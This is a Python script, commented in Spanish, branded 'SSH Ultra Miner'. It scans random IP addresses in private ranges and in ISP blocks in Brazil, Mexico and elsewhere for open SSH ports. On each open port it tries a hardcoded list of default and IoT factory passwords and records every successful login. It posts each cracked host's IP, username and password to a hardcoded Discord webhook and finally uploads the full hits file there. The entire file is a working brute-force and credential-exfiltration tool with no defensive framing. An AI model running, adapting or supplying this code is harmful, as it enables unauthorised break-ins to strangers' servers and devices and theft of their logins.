#!/usr/bin/env python3
import socket
import time
import random
import threading
import paramiko
import sys
import json
import requests
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed
import hashlib

# =============================================
# CONFIGURACIÓN
# =============================================
DISCORD_WEBHOOK_URL = "https://discord.com/api/webhooks/1467370261618888984/DbciPM6YgUZsQBL7sUanfSKOd7pU-XOuKAA747SgoGmt78RdNlC_FncDjJU6sjo_-FjJ"
SCAN_DURATION = 600  # 10 minutos en segundos
MAX_THREADS = 500
OUTPUT_FILE = "ssh_hits.txt"
LOG_FILE = "miner_log.json"

# =============================================
# CREDENCIALES SSH MÁS EFECTIVAS (Top 50)
# =============================================
SSH_CREDS = [
    # TOP 10 - Las más comunes
    ("root", ""),
    ("admin", ""),
    ("root", "root"),
    ("admin", "admin"),
    ("root", "123456"),
    ("admin", "123456"),
    ("root", "password"),
    ("admin", "password"),
    ("root", "12345678"),
    ("admin", "12345678"),
    
    # TOP 20 - Numéricas
    ("root", "123456789"),
    ("admin", "123456789"),
    ("root", "1234567890"),
    ("admin", "1234567890"),
    ("root", "12345"),
    ("admin", "12345"),
    ("root", "1234"),
    ("admin", "1234"),
    ("root", "123"),
    ("admin", "123"),
    
    # TOP 30 - Fábrica
    ("root", "admin"),
    ("admin", "root"),
    ("root", "toor"),
    ("root", "pass"),
    ("admin", "pass"),
    ("root", "admin123"),
    ("admin", "admin123"),
    ("root", "administrator"),
    ("admin", "administrator"),
    ("root", "default"),
    
    # TOP 40 - Específicas
    ("root", "xc3511"),
    ("root", "vizxv"),
    ("root", "jvbzd"),
    ("root", "7ujMko0admin"),
    ("root", "Zte521"),
    ("root", "hi3518"),
    ("admin", "888888"),
    ("admin", "1111"),
    ("admin", "666666"),
    ("admin", "admin1234"),
    
    # TOP 50 - Varias
    ("ubuntu", "ubuntu"),
    ("pi", "raspberry"),
    ("test", "test"),
    ("user", "user"),
    ("guest", "guest"),
    ("support", "support"),
    ("operator", "operator"),
    ("service", "service"),
    ("root", "!@#$%"),
    ("admin", "!@#$%"),
]

# =============================================
# RANGOS IP ACTIVOS PARA MINERÍA RÁPIDA
# =============================================
HOT_RANGES = [
    # Redes privadas (70%)
    ("192.168.0.0", "192.168.255.255"),
    ("10.0.0.0", "10.255.255.255"),
    ("172.16.0.0", "172.31.255.255"),
    
    # ISPs comunes (30%)
    ("187.0.0.0", "187.63.255.255"),  # Brasil
    ("177.0.0.0", "177.31.255.255"),  # Brasil
    ("179.0.0.0", "179.63.255.255"),  # Brasil
    ("201.0.0.0", "201.63.255.255"),  # México
    ("45.0.0.0", "45.63.255.255"),
    ("46.0.0.0", "46.63.255.255"),
    ("31.0.0.0", "31.63.255.255"),
    ("93.0.0.0", "93.63.255.255"),
]

# =============================================
# PUERTOS SSH MÁS COMUNES
# =============================================
SSH_PORTS = [
    22,      # Standard SSH
    2222,    # Alternate SSH
    22222,   # Common alternate
    22223,
    22224,
    2200,
    2201,
    2202,
]

# =============================================
# CLASE SSH MINER RÁPIDO
# =============================================
class SSHMiner:
    def __init__(self):
        self.running = True
        self.start_time = time.time()
        self.hits = []
        self.stats = {
            'scanned': 0,
            'open_ports': 0,
            'hits': 0,
            'failed': 0,
            'ips_generated': 0,
            'speed': 0
        }
        self.lock = threading.Lock()
        
        # Inicializar archivos
        self.init_files()
        
        print(f"[⚡] SSH Miner iniciado - Duración: {SCAN_DURATION}s")
    
    def init_files(self):
        """Inicializar archivos de salida"""
        # Archivo TXT simple
        with open(OUTPUT_FILE, 'w') as f:
            f.write(f"# SSH HITS - {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write("# Formato: IP:PORT:USER:PASSWORD\n\n")
        
        # Archivo JSON para logs
        with open(LOG_FILE, 'w') as f:
            json.dump({
                'start_time': datetime.now().isoformat(),
                'duration': SCAN_DURATION,
                'hits': []
            }, f, indent=2)
    
    def generate_random_ip(self):
        """Generar IP aleatoria de rangos calientes"""
        start_range, end_range = random.choice(HOT_RANGES)
        start = list(map(int, start_range.split('.')))
        end = list(map(int, end_range.split('.')))
        
        ip_parts = []
        for i in range(4):
            ip_parts.append(str(random.randint(start[i], end[i])))
        
        return ".".join(ip_parts)
    
    def check_port_fast(self, ip, port, timeout=0.3):
        """Verificación ultra rápida de puerto"""
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(timeout)
        
        try:
            # Usar connect_ex para no lanzar excepción
            result = sock.connect_ex((ip, port))
            sock.close()
            return result == 0
        except:
            sock.close()
            return False
    
    def try_ssh_login_fast(self, ip, port, username, password, timeout=1.5):
        """Intento de login SSH ultra rápido"""
        try:
            ssh = paramiko.SSHClient()
            ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            
            # Configuración para máxima velocidad
            ssh.connect(
                ip, port,
                username=username or '',
                password=password or '',
                timeout=timeout,
                look_for_keys=False,
                allow_agent=False,
                banner_timeout=timeout,
                auth_timeout=timeout
            )
            
            # Verificar conexión exitosa
            try:
                ssh.exec_command("echo OK", timeout=0.5)
            except:
                pass
            
            ssh.close()
            return True
            
        except paramiko.AuthenticationException:
            return False
        except Exception:
            return False
    
    def process_ip(self, ip):
        """Procesar una IP para SSH"""
        if not self.running:
            return None
        
        # Probar puertos SSH rápidamente
        for port in SSH_PORTS:
            if not self.running:
                return None
            
            # Verificación rápida de puerto
            if self.check_port_fast(ip, port, timeout=0.2):
                with self.lock:
                    self.stats['open_ports'] += 1
                
                # Intentar credenciales rápidamente (solo las top 15)
                creds_to_try = SSH_CREDS[:15]  # Solo las 15 más efectivas
                
                for username, password in creds_to_try:
                    if not self.running:
                        return None
                    
                    if self.try_ssh_login_fast(ip, port, username, password, timeout=1):
                        # ¡HIT ENCONTRADO!
                        hit_data = {
                            'ip': ip,
                            'port': port,
                            'username': username or 'none',
                            'password': password or 'empty',
                            'timestamp': datetime.now().isoformat(),
                            'protocol': 'SSH'
                        }
                        
                        with self.lock:
                            self.stats['hits'] += 1
                            self.hits.append(hit_data)
                        
                        # Guardar en archivos
                        self.save_hit(hit_data)
                        
                        # Enviar a Discord
                        self.send_to_discord(hit_data)
                        
                        print(f"[🎯] HIT: {ip}:{port} - {username}:{password}")
                        break  # Pasar a siguiente IP
        
        with self.lock:
            self.stats['scanned'] += 1
        
        return None
    
    def save_hit(self, hit_data):
        """Guardar hit en archivos"""
        # Formato simple para TXT
        txt_line = f"{hit_data['ip']}:{hit_data['port']}:{hit_data['username']}:{hit_data['password']}\n"
        
        with self.lock:
            with open(OUTPUT_FILE, 'a') as f:
                f.write(txt_line)
            
            # Actualizar JSON
            try:
                with open(LOG_FILE, 'r') as f:
                    data = json.load(f)
            except:
                data = {'hits': []}
            
            data['hits'].append(hit_data)
            
            with open(LOG_FILE, 'w') as f:
                json.dump(data, f, indent=2)
    
    def send_to_discord(self, hit_data):
        """Enviar hit a Discord webhook"""
        if not DISCORD_WEBHOOK_URL or "YOUR_WEBHOOK" in DISCORD_WEBHOOK_URL:
            return
        
        # Crear embed de Discord
        embed = {
            "title": "🚨 NUEVO SSH HIT ENCONTRADO",
            "color": 0x00ff00,
            "fields": [
                {"name": "IP", "value": f"`{hit_data['ip']}`", "inline": True},
                {"name": "Puerto", "value": f"`{hit_data['port']}`", "inline": True},
                {"name": "Protocolo", "value": hit_data['protocol'], "inline": True},
                {"name": "Usuario", "value": f"`{hit_data['username']}`", "inline": True},
                {"name": "Contraseña", "value": f"`{hit_data['password']}`", "inline": True},
                {"name": "Hora", "value": hit_data['timestamp'][11:19], "inline": True}
            ],
            "footer": {
                "text": f"SSH Miner • Total hits: {self.stats['hits']}"
            }
        }
        
        payload = {
            "embeds": [embed],
            "username": "SSH Miner Bot",
            "avatar_url": "https://cdn-icons-png.flaticon.com/512/3067/3067256.png"
        }
        
        try:
            requests.post(DISCORD_WEBHOOK_URL, json=payload, timeout=2)
        except:
            pass  # Silenciar errores de Discord
    
    def send_stats_to_discord(self):
        """Enviar estadísticas a Discord"""
        if not DISCORD_WEBHOOK_URL or "YOUR_WEBHOOK" in DISCORD_WEBHOOK_URL:
            return
        
        elapsed = time.time() - self.start_time
        speed = self.stats['scanned'] / elapsed if elapsed > 0 else 0
        
        embed = {
            "title": "📊 ESTADÍSTICAS SSH MINER",
            "color": 0x3498db,
            "fields": [
                {"name": "IPs Escaneadas", "value": f"`{self.stats['scanned']:,}`", "inline": True},
                {"name": "Puertos Abiertos", "value": f"`{self.stats['open_ports']:,}`", "inline": True},
                {"name": "Hits SSH", "value": f"`{self.stats['hits']:,}`", "inline": True},
                {"name": "Velocidad", "value": f"`{speed:.1f} IPs/s`", "inline": True},
                {"name": "Tiempo Transcurrido", "value": f"`{elapsed:.0f}s`", "inline": True},
                {"name": "Tasa de Éxito", "value": f"`{(self.stats['hits']/max(1, self.stats['scanned'])*100):.2f}%`", "inline": True}
            ],
            "footer": {
                "text": f"Última actualización • {datetime.now().strftime('%H:%M:%S')}"
            }
        }
        
        payload = {
            "embeds": [embed]
        }
        
        try:
            requests.post(DISCORD_WEBHOOK_URL, json=payload, timeout=3)
        except:
            pass
    
    def show_stats(self):
        """Mostrar estadísticas en consola"""
        elapsed = time.time() - self.start_time
        remaining = max(0, SCAN_DURATION - elapsed)
        
        with self.lock:
            scanned = self.stats['scanned']
            open_ports = self.stats['open_ports']
            hits = self.stats['hits']
        
        if elapsed > 0:
            speed = scanned / elapsed
            hit_rate = (hits / max(1, scanned)) * 100
        else:
            speed = 0
            hit_rate = 0
        
        print(f"""
{'='*70}
[⚡] SSH MINER - MINERÍA ULTRARRÁPIDA
{'='*70}
[⏱️] Tiempo: {elapsed:.0f}s / {SCAN_DURATION}s ({remaining:.0f}s restantes)
[🔍] IPs Escaneadas: {scanned:,}
[🔓] Puertos SSH Abiertos: {open_ports:,}
[🎯] Hits Encontrados: {hits:,}
[📈] Tasa de Hits: {hit_rate:.2f}%
[⚡] Velocidad: {speed:.1f} IPs/segundo
[📊] Ratio: {hits}/{scanned} ({hit_rate:.2f}%)
[💾] Archivo: {OUTPUT_FILE}
{'='*70}
""")
        
        # Mostrar últimos 5 hits
        if self.hits:
            print("[🔄] ÚLTIMOS 5 HITS:")
            for i, hit in enumerate(self.hits[-5:], 1):
                print(f"  {i}. {hit['ip']}:{hit['port']} - {hit['username']}:{hit['password']}")
            print()
    
    def worker(self, worker_id):
        """Worker de minería"""
        print(f"[Thread {worker_id:03d}] Iniciado")
        
        while self.running and (time.time() - self.start_time) < SCAN_DURATION:
            ip = self.generate_random_ip()
            
            with self.lock:
                self.stats['ips_generated'] += 1
            
            # Procesar IP
            self.process_ip(ip)
            
            # Pequeña pausa para no saturar
            time.sleep(0.001)
        
        print(f"[Thread {worker_id:03d}] Finalizado")
    
    def start_mining(self, threads=MAX_THREADS):
        """Iniciar minería de SSH"""
        print(f"""
╔══════════════════════════════════════════════╗
║           SSH ULTRA MINER v3.0               ║
║           =====================              ║
║   ⚡  Minería SSH ultrarrápida               ║
║   ⏱️  Duración: {SCAN_DURATION//60} minutos              ║
║   🎯  {threads} threads concurrentes        ║
║   🔑  {len(SSH_CREDS)} credenciales top      ║
║   📊  Estadísticas en tiempo real           ║
║   📡  Envío a Discord automático            ║
║   💾  Guardado en {OUTPUT_FILE:<15} ║
╚══════════════════════════════════════════════╝
""")
        
        print(f"[⚡] Iniciando minería en 3 segundos...")
        time.sleep(3)
        
        # Crear threads
        thread_list = []
        for i in range(threads):
            t = threading.Thread(target=self.worker, args=(i+1,))
            t.daemon = True
            t.start()
            thread_list.append(t)
        
        print(f"[✅] {len(thread_list)} workers activos")
        print("[🔥] MINANDO SSH A MÁXIMA VELOCIDAD...\n")
        
        # Loop principal con estadísticas
        stats_counter = 0
        try:
            while self.running and (time.time() - self.start_time) < SCAN_DURATION:
                time.sleep(5)  # Actualizar cada 5 segundos
                
                # Mostrar estadísticas
                self.show_stats()
                stats_counter += 1
                
                # Enviar a Discord cada 30 segundos
                if stats_counter % 6 == 0:  # 5s * 6 = 30s
                    self.send_stats_to_discord()
                
        except KeyboardInterrupt:
            print("\n[!] Minería interrumpida por usuario")
        
        # Finalizar
        self.running = False
        
        # Esperar threads
        for t in thread_list:
            t.join(timeout=1)
        
        # Resultados finales
        print("\n" + "="*70)
        print("[🏁] MINERÍA FINALIZADA")
        print("="*70)
        self.show_final_results()
        
        # Enviar resultados finales a Discord
        self.send_final_results_to_discord()
    
    def show_final_results(self):
        """Mostrar resultados finales"""
        elapsed = time.time() - self.start_time
        
        with self.lock:
            scanned = self.stats['scanned']
            hits = self.stats['hits']
            open_ports = self.stats['open_ports']
        
        speed = scanned / elapsed if elapsed > 0 else 0
        hit_rate = (hits / max(1, scanned)) * 100
        
        print(f"""
╔══════════════════════════════════════════════╗
║           RESULTADOS FINALES                 ║
║           ===================                ║
║   ⏱️  Duración total: {elapsed:.1f}s        ║
║   🔍  IPs escaneadas: {scanned:,}          ║
║   🔓  Puertos abiertos: {open_ports:,}     ║
║   🎯  Hits SSH encontrados: {hits:,}       ║
║   ⚡  Velocidad promedio: {speed:.1f} IPs/s ║
║   📈  Tasa de éxito: {hit_rate:.2f}%       ║
║   💾  Hits guardados en: {OUTPUT_FILE}     ║
║   📋  Log completo en: {LOG_FILE}          ║
╚══════════════════════════════════════════════╝
""")
        
        # Mostrar todos los hits
        if hits > 0:
            print(f"\n[📋] TODOS LOS HITS ENCONTRADOS ({hits}):")
            print("-" * 60)
            
            for hit in self.hits:
                print(f"{hit['ip']}:{hit['port']}:{hit['username']}:{hit['password']}")
            
            print("-" * 60)
            
            # Guardar resumen
            summary_file = f"summary_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
            with open(summary_file, 'w') as f:
                f.write(f"SSH MINER SUMMARY\n")
                f.write(f"=================\n")
                f.write(f"Fecha: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
                f.write(f"Duración: {elapsed:.1f}s\n")
                f.write(f"IPs escaneadas: {scanned}\n")
                f.write(f"Hits encontrados: {hits}\n")
                f.write(f"Velocidad: {speed:.1f} IPs/s\n")
                f.write(f"Tasa éxito: {hit_rate:.2f}%\n\n")
                f.write("HITS:\n")
                f.write("-----\n")
                for hit in self.hits:
                    f.write(f"{hit['ip']}:{hit['port']} - {hit['username']}:{hit['password']}\n")
            
            print(f"[💾] Resumen guardado en: {summary_file}")
    
    def send_final_results_to_discord(self):
        """Enviar resultados finales a Discord"""
        if not DISCORD_WEBHOOK_URL or "YOUR_WEBHOOK" in DISCORD_WEBHOOK_URL:
            return
        
        elapsed = time.time() - self.start_time
        with self.lock:
            hits = self.stats['hits']
            scanned = self.stats['scanned']
        
        hit_rate = (hits / max(1, scanned)) * 100
        
        # Crear archivo si hay hits
        if hits > 0:
            try:
                with open(OUTPUT_FILE, 'rb') as f:
                    files = {'file': ('ssh_hits.txt', f)}
                    
                    payload = {
                        "content": f"## 🏁 MINERÍA SSH FINALIZADA\n"
                                  f"**Duración:** {elapsed:.1f}s\n"
                                  f"**IPs Escaneadas:** {scanned:,}\n"
                                  f"**Hits Encontrados:** {hits:,}\n"
                                  f"**Tasa de Éxito:** {hit_rate:.2f}%\n\n"
                                  f"Archivo adjunto con todos los hits."
                    }
                    
                    requests.post(DISCORD_WEBHOOK_URL, data=payload, files=files, timeout=10)
            except:
                pass

# =============================================
# FUNCIÓN PRINCIPAL
# =============================================
def main():
    """Función principal"""
    print("""
╔══════════════════════════════════════════════╗
║           SSH ULTRA MINER v3.0               ║
║           =====================              ║
║   ⚡  Minería masiva de SSH                  ║
║   🎯  Solo busca credenciales SSH           ║
║   📡  Envía hits a Discord                  ║
║   💾  Guarda en archivo TXT                 ║
║   ⏱️  Dura 10 minutos automáticamente       ║
╚══════════════════════════════════════════════╝
""")
    
    # Verificar paramiko
    try:
        import paramiko
    except ImportError:
        print("[❌] ERROR: paramiko no instalado")
        print("[ℹ️] Instalar: pip install paramiko requests")
        sys.exit(1)
    
    # Verificar requests para Discord
    try:
        import requests
    except ImportError:
        print("[⚠️] ADVERTENCIA: requests no instalado")
        print("[ℹ️] Instalar: pip install requests para Discord webhook")
        DISCORD_WEBHOOK_URL = ""
    
    # Configurar threads
    threads = input(f"[?] Número de threads [{MAX_THREADS}]: ").strip()
    try:
        threads = int(threads) if threads else MAX_THREADS
        threads = min(max(threads, 10), 1000)  # Límite: 10-1000
    except:
        threads = MAX_THREADS
    
    # Configurar duración
    duration = input(f"[?] Duración en minutos [10]: ").strip()
    try:
        minutes = int(duration) if duration else 10
        global SCAN_DURATION
        SCAN_DURATION = minutes * 60
    except:
        pass
    
    print(f"\n[⚙️] Configuración:")
    print(f"   Threads: {threads}")
    print(f"   Duración: {SCAN_DURATION//60} minutos ({SCAN_DURATION} segundos)")
    print(f"   Discord Webhook: {'✅' if DISCORD_WEBHOOK_URL and 'YOUR_WEBHOOK' not in DISCORD_WEBHOOK_URL else '❌ No configurado'}")
    print(f"   Archivo de salida: {OUTPUT_FILE}")
    
    # Iniciar minería
    miner = SSHMiner()
    
    try:
        miner.start_mining(threads)
    except KeyboardInterrupt:
        print("\n[👋] Programa terminado")
    except Exception as e:
        print(f"\n[❌] Error: {e}")
        import traceback
        traceback.print_exc()

# =============================================
# EJECUTAR
# =============================================
if __name__ == "__main__":
    # Banner de inicio
    print("""
███████╗███████╗██╗  ██╗    ███╗   ███╗██╗███╗   ██╗███████╗██████╗ 
██╔════╝██╔════╝██║  ██║    ████╗ ████║██║████╗  ██║██╔════╝██╔══██╗
███████╗███████╗███████║    ██╔████╔██║██║██╔██╗ ██║█████╗  ██████╔╝
╚════██║╚════██║██╔══██║    ██║╚██╔╝██║██║██║╚██╗██║██╔══╝  ██╔══██╗
███████║███████║██║  ██║    ██║ ╚═╝ ██║██║██║ ╚████║███████╗██║  ██║
╚══════╝╚══════╝╚═╝  ╚═╝    ╚═╝     ╚═╝╚═╝╚═╝  ╚═══╝╚══════╝╚═╝  ╚═╝
                                                                     
                   ULTRA FAST SSH CREDENTIAL MINER
""")
    
    main()
